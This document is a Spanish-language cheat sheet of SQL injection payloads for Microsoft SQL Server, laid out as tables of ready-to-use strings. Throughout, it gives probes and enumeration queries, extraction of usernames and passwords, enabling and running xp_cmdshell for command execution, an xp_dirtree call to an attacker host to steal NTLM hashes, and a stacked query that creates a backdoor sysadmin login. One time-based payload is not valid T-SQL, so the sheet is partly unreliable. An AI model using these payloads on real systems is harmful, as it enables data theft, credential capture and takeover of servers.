tags:
  - sqli
  - mssql
  - database
  - injection

# MSSQL SQL Injection

## Detección

| Comilla simple | `'` |
| WAITFOR (time-based) | `'; WAITFOR DELAY '0:0:5'-- -` |
| OR verdadero | `' OR 1=1-- -` |
| Error | `' AND 1=CONVERT(int,@@version)-- -` |

## Versión y motor

| Versión | `' UNION SELECT NULL,@@version,NULL-- -` |
| Usuario | `' UNION SELECT NULL,SYSTEM_USER,NULL-- -` |
| DB actual | `' UNION SELECT NULL,DB_NAME(),NULL-- -` |
| Hostname | `' UNION SELECT NULL,@@servername,NULL-- -` |

## Enumeración de tablas

| Listar tablas | `' UNION SELECT NULL,STRING_AGG(table_name,','),NULL FROM information_schema.tables WHERE table_type='BASE TABLE'-- -` |
| Listar BDs | `' UNION SELECT NULL,STRING_AGG(name,','),NULL FROM master..sysdatabases-- -` |

## Enumeración de columnas

| Columnas | `' UNION SELECT NULL,STRING_AGG(column_name,','),NULL FROM information_schema.columns WHERE table_name='TABLE_NAME'-- -` |

## Extracción de datos

| STRING_AGG | `' UNION SELECT NULL,STRING_AGG(username+':'+password,','),NULL FROM users-- -` |
| Con CONCAT | `' UNION SELECT NULL,username+':'+password,NULL FROM users-- -` |

## RCE (xp_cmdshell)

| Ejecutar | `'; EXEC xp_cmdshell 'whoami';-- -` |
| Habilitar | `'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;-- -` |
| NTLM hash steal | `'; EXEC master..xp_dirtree '\\\\ATTACKER_IP\\share';-- -` |

## Stacked queries

| Crear sysadmin | `'; CREATE LOGIN hacker WITH PASSWORD='P@ssw0rd'; EXEC sp_addsrvrolemember 'hacker','sysadmin';-- -` |

## Blind

| Boolean | `' AND SUBSTRING(DB_NAME(),1,1)='a'-- -` |
| Time-based | `' AND IF(1=1) WAITFOR DELAY '0:0:5'-- -` |
| Condicional | `'; IF (SUBSTRING(DB_NAME(),1,1)='a') WAITFOR DELAY '0:0:5';-- -` |
